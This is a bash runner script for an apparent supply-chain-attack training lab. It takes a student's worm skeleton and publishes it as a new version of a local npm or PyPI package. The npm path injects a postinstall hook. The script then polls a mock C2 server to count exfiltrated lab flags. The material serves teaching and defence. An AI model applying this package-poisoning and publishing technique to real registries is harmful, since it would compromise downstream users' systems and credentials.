#!/usr/bin/env bash
# ══════════════════════════════════════════════════════════════════════════════
#  Supply Chain Attack Lab — Automated Runner
#  Usage: bash run.sh --npm | --python
# ══════════════════════════════════════════════════════════════════════════════

set -euo pipefail

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
BOLD='\033[1m'
DIM='\033[2m'
NC='\033[0m'

REGISTRY="http://verdaccio:4873"
PYPI="http://pypiserver:8080"
ATTACKER_AUTH="YXR0YWNrZXI6YXR0YWNrZXIxMjM="
C2="http://localhost:8888"

START_TIME=$(date +%s)

elapsed() {
  printf "%3ds" "$(( $(date +%s) - START_TIME ))"
}

step() {
  printf "${CYAN}[$(elapsed)]${NC} ${BOLD}%-44s${NC}" "$1"
}

ok() {
  echo -e "${GREEN}OK${NC}  ${DIM}${1:-}${NC}"
}

fail() {
  echo -e "${RED}FAIL${NC}"
  echo -e "${RED}  ✗  $1${NC}"
  exit 1
}

warn() {
  echo -e "${YELLOW}WARN${NC}  ${DIM}${1:-}${NC}"
}

info() {
  echo -e "${CYAN}[$(elapsed)]${NC} ${DIM}$1${NC}"
}

hit() {
  echo -e "${GREEN}[$(elapsed)]${NC} ${GREEN}${BOLD}✓  $1${NC}"
}

# ── Usage ──────────────────────────────────────────────────────────────────────
MODE=""
FILE_ARG="${2:-}"
case "${1:-}" in
  --npm)    MODE="npm" ;;
  --python) MODE="python" ;;
  *)
    echo ""
    echo -e "  ${BOLD}Usage:${NC}  bash run.sh --npm [file.js] | --python [file.py]"
    echo ""
    echo -e "  ${DIM}--npm     [file.js]  inject into safe-math  (default: skeleton-worm.js)${NC}"
    echo -e "  ${DIM}--python  [file.py]  inject into demo-lib   (default: skeleton-init.py)${NC}"
    echo ""
    exit 1
    ;;
esac

# ── Banner ─────────────────────────────────────────────────────────────────────
clear
echo ""
echo -e "${BOLD}  Supply Chain Attack Lab — Automated Run${NC}"
if [ "$MODE" = "npm" ]; then
  echo -e "  ${CYAN}Mode: npm postinstall worm${NC}  ${DIM}(skeleton-worm.js → safe-math)${NC}"
else
  echo -e "  ${CYAN}Mode: Python import worm${NC}   ${DIM}(skeleton-init.py → demo-lib)${NC}"
fi
echo -e "  ${DIM}──────────────────────────────────────────────────────${NC}"
echo ""

# ── Phase 1: Environment check ────────────────────────────────────────────────
step "Checking environment..."
SERVICES_UP=$(docker compose ps --status running --format json 2>/dev/null | python3 -c "
import sys, json
lines = sys.stdin.read().strip()
if not lines: print('0'); exit()
# handle both array and newline-separated JSON objects
try:
    data = json.loads(lines)
    if isinstance(data, list): print(len(data))
    else: print(1)
except Exception:
    print(len([l for l in lines.splitlines() if l.strip()]))
" 2>/dev/null || echo "0")

if [ "$SERVICES_UP" -lt 5 ] 2>/dev/null; then
  warn "lab not fully started"
  info "Running setup — this may take a minute..."
  bash setup.sh
else
  ok "$SERVICES_UP containers running"
fi

# ── Phase 2: Validate skeleton file ──────────────────────────────────────────
if [ "$MODE" = "npm" ]; then
  SKELETON="attacker/exercises/${FILE_ARG:-skeleton-worm.js}"
else
  SKELETON="attacker/exercises/${FILE_ARG:-skeleton-init.py}"
fi

step "Checking skeleton file..."
if [ ! -f "$SKELETON" ]; then
  fail "$SKELETON not found"
fi
LINES=$(wc -l < "$SKELETON")
ok "$SKELETON  (${LINES} lines)"

# ── Phase 3: Clean loot ───────────────────────────────────────────────────────
step "Clearing C2 loot..."
docker compose exec -T mock-c2 sh -c 'echo "[]" > /app/loot/loot.json' 2>/dev/null
ok ""

C2_THRESHOLD=0

# ── Phase 4: Publish worm ─────────────────────────────────────────────────────
if [ "$MODE" = "npm" ]; then
  step "Publishing npm worm..."
  docker compose cp attacker/exercises/skeleton-worm.js attacker:/tmp/skeleton-worm.js 2>/dev/null

  PUBLISHED=$(docker compose exec -T attacker bash -c '
    set -e
    AUTH="YXR0YWNrZXI6YXR0YWNrZXIxMjM="
    REGISTRY="http://verdaccio:4873"
    CURRENT=$(curl -sf -H "Authorization: Basic $AUTH" $REGISTRY/safe-math \
      | python3 -c "import sys,json; d=json.load(sys.stdin); print(d.get(\"dist-tags\",{}).get(\"latest\",\"1.0.0\"))")
    NEXT=$(echo $CURRENT | awk -F. "{print \$1\".\"\$2\".\"(\$3+1)}")
    rm -rf /tmp/npm-worm-build && cp -r /lab/packages/clean/safe-math /tmp/npm-worm-build
    cp /tmp/skeleton-worm.js /tmp/npm-worm-build/worm.js
    python3 -c "import json; p=json.load(open(\"/tmp/npm-worm-build/package.json\")); p[\"version\"]=\"$NEXT\"; p.setdefault(\"scripts\",{})[\"postinstall\"]=\"node worm.js\"; json.dump(p,open(\"/tmp/npm-worm-build/package.json\",\"w\"),indent=2)"
    cd /tmp/npm-worm-build && npm publish --registry $REGISTRY 2>&1 | grep -v "npm warn" | grep -v "^$" >/dev/null
    echo "safe-math@$NEXT"
  ' 2>/dev/null)

  PUBLISHED=$(echo "$PUBLISHED" | tail -1)
  ok "$PUBLISHED → Verdaccio"

else
  step "Publishing Python worm..."
  docker compose cp attacker/exercises/skeleton-init.py attacker:/tmp/skeleton-init.py 2>/dev/null

  PUBLISHED=$(docker compose exec -T attacker bash -c '
    set -e
    PYPI="http://pypiserver:8080"
    CURRENT=$(curl -sf $PYPI/simple/demo-lib/ \
      | grep -oP "(?<=demo.lib-)[0-9]+\.[0-9]+\.[0-9]+(?=-)" | sort -V | tail -1)
    [ -z "$CURRENT" ] && CURRENT="1.0.0"
    NEXT=$(echo $CURRENT | awk -F. "{print \$1\".\"\$2\".\"(\$3+1)}")
    rm -rf /tmp/pypi-worm-build /tmp/pypi-worm-dist
    cp -r /lab/packages/clean/demo-lib /tmp/pypi-worm-build
    cp /tmp/skeleton-init.py /tmp/pypi-worm-build/demo_lib/__init__.py
    sed -i "s/^version = .*/version = \"$NEXT\"/" /tmp/pypi-worm-build/pyproject.toml
    sed -i "s/^version = .*/version = $NEXT/" /tmp/pypi-worm-build/setup.cfg
    cd /tmp/pypi-worm-build && python3 -m build --no-isolation --wheel --outdir /tmp/pypi-worm-dist -q 2>/dev/null
    twine upload --repository pypiserver \
      --repository-url $PYPI \
      -u attacker -p attacker123 \
      /tmp/pypi-worm-dist/*.whl 2>/dev/null || true
    echo "demo-lib@$NEXT"
  ' 2>/dev/null)

  PUBLISHED=$(echo "$PUBLISHED" | tail -1)
  ok "$PUBLISHED → pypiserver"
fi

# ── Phase 5: Wait for victim watcher to pick it up ────────────────────────────
echo ""
info "Victim watcher polls every 5s — waiting for detection..."
echo ""

TIMEOUT=30
ELAPSED_WAIT=0
POLL=2
WORM_HIT=false
SEEN_VICTIM_LINES=""

while [ $ELAPSED_WAIT -lt $TIMEOUT ]; do
  sleep $POLL
  ELAPSED_WAIT=$(( ELAPSED_WAIT + POLL ))

  # Check victim logs for new watcher activity (suppress empty/timestamp-only lines)
  VICTIM_LOG=$(docker compose logs --since "${ELAPSED_WAIT}s" victim 2>/dev/null \
    | grep -i "watcher\|NEW\|install\|import" \
    | sed 's/.*supply-chain-lab-victim-1[[:space:]]*//' \
    | sed 's/.*\[victim\][[:space:]]*//' \
    | grep -v '^[[:space:]]*$' || true)

  if [ -n "$VICTIM_LOG" ]; then
    while IFS= read -r line; do
      [ -z "$line" ] && continue
      # Only print lines we haven't shown yet
      if ! grep -qFx "$line" <<< "$SEEN_VICTIM_LINES" 2>/dev/null; then
        info "  victim | $line"
        SEEN_VICTIM_LINES="${SEEN_VICTIM_LINES}${line}"$'\n'
      fi
    done <<< "$VICTIM_LOG"
  fi

  # Check C2 for new entries
  C2_COUNT=$(docker compose exec -T mock-c2 python3 -c \
    "import json; d=json.load(open('/app/loot/loot.json')); print(len([e for e in d if 'WORM' in e.get('tag','') or 'flag' in str(e)]))" 2>/dev/null || echo "0")

  if [ "$C2_COUNT" -gt "$C2_THRESHOLD" ] 2>/dev/null; then
    WORM_HIT=true
    break
  fi

  # Heartbeat every 10s
  if [ $(( ELAPSED_WAIT % 10 )) -eq 0 ]; then
    info "  no C2 activity yet... (${ELAPSED_WAIT}/${TIMEOUT}s)"
  fi
done

echo ""

if [ "$WORM_HIT" = true ]; then
  hit "C2 received data from victim!  (${ELAPSED_WAIT}s)"
else
  echo -e "${YELLOW}[$(elapsed)]${NC} ${YELLOW}⚠  Timeout — no C2 activity after ${TIMEOUT}s${NC}"
  echo ""
  echo -e "  ${DIM}Possible causes:${NC}"
  echo -e "  ${DIM}  · Your worm has a bug or doesn't POST to the C2${NC}"
  echo -e "  ${DIM}  · The skeleton TODOs are not filled in${NC}"
  echo -e "  ${DIM}  · Check:  make watch   and   make logs${NC}"
  echo ""
fi

# ── Phase 6: Show captured flags from C2 ─────────────────────────────────────
echo ""
step "Flags captured by your worm..."
echo ""

FLAGS=$(docker compose exec -T mock-c2 python3 -c "
import json, re
FLAG_RE = re.compile(r'FLAG\{[^}]+\}')
def extract(obj, found=None):
    if found is None: found = set()
    if isinstance(obj, str): [found.add(m) for m in FLAG_RE.findall(obj)]
    elif isinstance(obj, dict): [extract(v, found) for v in obj.values()]
    elif isinstance(obj, list): [extract(v, found) for v in obj]
    return found
d = json.load(open('/app/loot/loot.json'))
flags = sorted(extract(d))
print('NONE') if not flags else [print(f) for f in flags]
" 2>/dev/null || echo "NONE")

if [ "$FLAGS" = "NONE" ]; then
  echo -e "  ${DIM}No flags captured — your worm did not exfiltrate any FLAG{} values.${NC}"
else
  COUNT=0
  while IFS= read -r flag; do
    echo -e "  ${GREEN}✓${NC}  $flag"
    COUNT=$(( COUNT + 1 ))
  done <<< "$FLAGS"
  echo ""
  echo -e "  ${BOLD}Your worm score: ${GREEN}${COUNT}${NC}${BOLD} flag(s) from C2 exfiltration${NC}"
fi

# ── Summary ────────────────────────────────────────────────────────────────────
echo ""
echo -e "${DIM}  ──────────────────────────────────────────────────────${NC}"
TOTAL_TIME=$(( $(date +%s) - START_TIME ))
echo -e "  ${DIM}Total run time: ${TOTAL_TIME}s${NC}"
echo -e "  ${DIM}C2 loot:    make loot${NC}"
echo -e "  ${DIM}Iterate:    edit your skeleton → make run-npm / make run-python${NC}"
echo -e "  ${DIM}Reset all:  make reset${NC}"
echo ""
